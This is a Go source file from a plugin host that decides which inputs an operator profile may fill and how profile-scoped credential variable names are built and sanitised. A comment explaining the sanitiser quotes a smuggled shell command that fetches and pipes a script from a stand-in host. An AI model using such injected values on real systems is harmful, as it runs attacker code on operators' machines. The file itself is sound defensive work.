package plugin

import (
	"slices"
	"strings"
)

// This file is the plugin-facing half of profiles: which inputs an operator's
// named connection may fill, whether a capability has any such input at all,
// and the variable a profile-scoped credential is read from.
//
// Nothing here is declared by a plugin. Every one of these is *derived* from
// inputs the author already declared, which is what keeps the feature free of
// a proto change and — more to the point — keeps a hostile declaration from
// widening its own reach. A plugin that could mark its own inputs
// profile-fillable could mark the one that names a file.

// ProfileFillable reports whether an operator's profile may supply f on c.
//
// Three clauses. The first says what a profile is for; the last two are the
// security ones, and both are rules rather than descriptions of the tree as
// it stands today.
//
//   - Config-keyed, because that is already the channel an author offered to
//     an operator; or Local+EnvFallback, because that is already the channel
//     an author offered for a credential. Anything else is an input nobody
//     ever said an operator could set, and a profile is not the place to
//     start.
//
//   - Never a Path. builtin/kv's --identity is Path+Local+EnvFallback and
//     s3.object.get's --out is Path+Local, so both would otherwise qualify.
//     internal/mcp's checkPaths runs before Resolve and skips Local fields on
//     the reasoning that a caller cannot supply them — so a profile-filled
//     path would sit outside --root confinement twice over. A
//     profile chooses where a call *goes*, never what it reads or where it
//     writes.
//
//   - Never the input a capability declares as its Scope, nor one ScopeAlso
//     names. A grant is checked against the records named in the call; a
//     profile that could fill one of those inputs would change the record
//     after the gate had already run on the old one — for ScopeAlso, where a
//     rename lands, moved after a grant had passed the name it was given.
//     Nothing declares such an input today — this is here so nothing ever
//     can.
//
// Never inlined: it is handed a whole Capability, which was copied out at every
// loop over the inputs of one.
//
//go:noinline
func ProfileFillable(c Capability, f Field) bool {
	if f.Type == Path {
		return false
	}
	if c.Scope != "" && (f.Name == c.Scope || slices.Contains(c.ScopeAlso, f.Name)) {
		return false
	}
	return f.Config != "" || (f.Local && f.EnvFallback)
}

// IsScope reports whether f is the input c declares as its Scope, or one
// ScopeAlso names: the record a grant is checked against, which a call names and
// no profile fills (ProfileFillable's second security clause, said on its own).
//
// Exported for what has to *say why* a profile's value does not reach an input —
// a note on a `set:` line every read of a namespace ignores, a refusal that tells
// a person the connection states a value and the call still has to name it — and
// not to decide anything: what a profile may fill is ProfileFillable's alone, and
// TestAScopeIsNeverProfileFillable holds the two together.
func IsScope(c Capability, f Field) bool {
	return c.Scope != "" && (f.Name == c.Scope || slices.Contains(c.ScopeAlso, f.Name))
}

// Tunnellable reports whether any capability among caps declares an input a
// profile's forward could fill — the condition under which a `kube:` or an
// `ssh:` coordinate on a connection means anything at all.
//
// Derived from the declarations, like Profilable, so no plugin author states
// it and a rebuilt artifact can gain or lose it without the config file
// changing a character.
//
// **Every surface that offers a coordinate has to ask this first.** The
// resolver refuses a forward for a plugin that cannot use one, and `rta
// profile set` asks before it writes — but the TUI's connection editor
// offered the box to everything and saved what the runtime then refused. A
// plugin that reaches its cluster through kubectl declares no endpoint input
// at all, so the forward it was given would have been opened and ignored:
// real data from the plugin's own default destination, under a badge naming
// the profile. That is the failure profiles exist to prevent.

func Tunnellable(caps []Capability) bool {
	for _, c := range caps {
		for _, f := range c.Inputs {
			if f.Endpoint != EndpointNone && ProfileFillable(c, f) {
				return true
			}
		}
	}
	return false
}

// Profilable reports whether a profile could change anything about a call to
// c — which is to say whether --profile means something here.
//
// Derived rather than declared, so there is no proto field, no wire change
// and nothing a plugin author has to remember. It is also what makes
// `rta grant allow --profile X` safe with no marker of its own: builtin/grant
// declares no fillable input, so the host never activates a profile for it
// and the name reaches its handler as ordinary data.
func Profilable(c Capability) bool { return profilable(c.Inputs, c.Scope, c.ScopeAlso) }

// profilable is Profilable over the parts, so Capability.validate can ask the
// question while the capability is still being checked.
func profilable(inputs []Field, scope string, scopeAlso []string) bool {
	probe := Capability{Scope: scope, ScopeAlso: scopeAlso}
	for _, f := range inputs {
		if ProfileFillable(probe, f) {
			return true
		}
	}
	return false
}

// ProfileEnvVar is the variable a profile-scoped credential is read from:
// RTA_PROFILE_<PROFILE>_<INPUT>.
//
// Derived, never declared — the same property that makes LocalEnvVar safe, and
// for the same reason: a declared Env field would let a hostile declaration
// name AWS_SECRET_ACCESS_KEY and have the host hand it over.
//
// Strictly narrower than LocalEnvVar's RTA_<NS>_<INPUT>, which is the point.
// A namespace-wide variable is bound to the plugin, so it follows the
// connection wherever a profile points it; exporting this one is the
// operator's statement that this credential belongs to *this* connection.
// Resolve switches the namespace-wide layer off entirely whenever a profile is
// active.
//
// "profile" is a reserved namespace, so no plugin can produce a colliding
// LocalEnvVar.
//
// **One connection, unless two profile names make the boundary ambiguous**,
// and this comment used to claim otherwise — "it can never be paired with a
// different one", which is false and ProfileEnvAmbiguous says exactly when.
func ProfileEnvVar(profile, input string) string {
	return "RTA_PROFILE_" + envToken(profile) + "_" + envToken(input)
}

// ProfileEnvAmbiguous reports whether two profile names make each other's
// ProfileEnvVar spellings ambiguous.
//
// **No flat encoding of two dash-bearing names into one identifier can be
// injective, and this one is not.** The segments are joined with `_` and a
// dash inside either becomes `_` as well — the documented spelling, `ssl-mode`
// reading as SSL_MODE — so the separator is a character both segments produce
// and the boundary is not recoverable:
//
//	profile "staging-db", input "password"    → RTA_PROFILE_STAGING_DB_PASSWORD
//	profile "staging",    input "db-password" → RTA_PROFILE_STAGING_DB_PASSWORD
//
// Bind derives that name for both, so a credential exported for one connection
// is read into another. It is the same "repoint by spelling" Bind already
// refuses instance labels over, arriving through the other segment — and the
// reason it is detected here rather than encoded around is that there is no
// encoding to reach for. A wider separator does not help (`staging--db`
// produces `__` too), nor does a third segment; the only characters envToken
// cannot emit are lowercase, and a variable an operator has to type in mixed
// case is a worse answer than naming the two profiles that disagree.
//
// So the ambiguity is reported exactly, and only between names that actually
// coexist. `staging-db` on its own is a fine profile: it is `staging` arriving
// beside it that creates the question, which is why this takes two names and
// callers ask it of the configured set.
//
// The rule is lexical and needs no plugin, because the split can only fall in
// two places when one name's token plus a separator begins the other's. Two
// distinct legal names cannot share a token — envToken maps `-` to `_` and
// leaves the rest of the alphabet alone, which is one-to-one over
// `[a-z0-9-]` — so equality is not a case to handle.
func ProfileEnvAmbiguous(a, b string) bool {
	if a == b {
		return false
	}
	ta, tb := envToken(a), envToken(b)
	return strings.HasPrefix(tb, ta+"_") || strings.HasPrefix(ta, tb+"_")
}

// envToken renders one segment of a derived variable name, and guarantees the
// result is a shell identifier whatever it was given.
//
// **Every caller's input is already validated, and that is exactly why this
// filters anyway.** A plugin's name and its inputs match `^[a-z][a-z0-9-]*$`
// at registration and a profile's name matches `^[a-z0-9][a-z0-9-]{0,62}$`
// before it is written — so on every value this function is supposed to see,
// the filter changes nothing. The one that reached it anyway came from a
// config file somebody edited by hand, which the loader marks invalid and the
// profiles pane prints in red, and rta still built `RTA_PROFILE_A; CURL
// EVIL.SH|SH #_TOKEN` out of it and offered it as a line to paste into a
// shell.
//
// The lesson is not about that one path. An identifier derived from a string
// is only as safe as whichever validator happened to run first, in another
// package, at another time — so the guarantee belongs here, where the name is
// made. builtin/kv reached the same conclusion for `kv env` and wrote its own
// filter; this is that filter, at the other place names are derived.
// A dash becomes an underscore because that is the documented spelling —
// `RTA_PG_SSL_MODE` for `ssl-mode` — and everything else becomes one too,
// because a name that has to be mangled has already failed validation and the
// only thing left to get right is that it cannot be read as syntax.
//
// No leading-digit guard, unlike builtin/kv's: every caller prefixes a
// constant (`RTA_`, `RTA_PROFILE_`), so a token is never the first character
// of the identifier it lands in.
func envToken(s string) string {
	var sb strings.Builder
	for _, r := range strings.ToUpper(s) {
		if (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
			sb.WriteRune(r)
			continue
		}
		sb.WriteRune('_')
	}
	return sb.String()
}

// Namespace is the plugin part of a capability ID: "kv" of "kv.get".
//
// Here rather than in each package that needs it. internal/grant has had its
// own copy since grants could name a whole plugin, and internal/profile needs
// the identical answer to decide which plugin a profile configures — two
// callers deriving the same fact from the same string is one definition too
// many, and the one that lives beside Capability.ID is the one that cannot
// drift from it.
func Namespace(capID string) string {
	ns, _, _ := strings.Cut(capID, ".")
	return ns
}
